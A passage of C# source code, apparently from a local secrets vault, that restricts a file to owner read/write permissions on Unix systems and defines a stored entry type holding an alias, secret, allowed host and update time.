        if (!OperatingSystem.IsWindows())
        {
            try
            {
                File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite);
            }
            catch
            {
                // Best-effort chmod 0600
            }
        }
    }

    private sealed class StoredVaultEntry
    {
        public string Alias { get; set; } = string.Empty;
        public string Secret { get; set; } = string.Empty;
        public string? AllowedHost { get; set; }
        public DateTimeOffset UpdatedUtc { get; set; }
    }
}
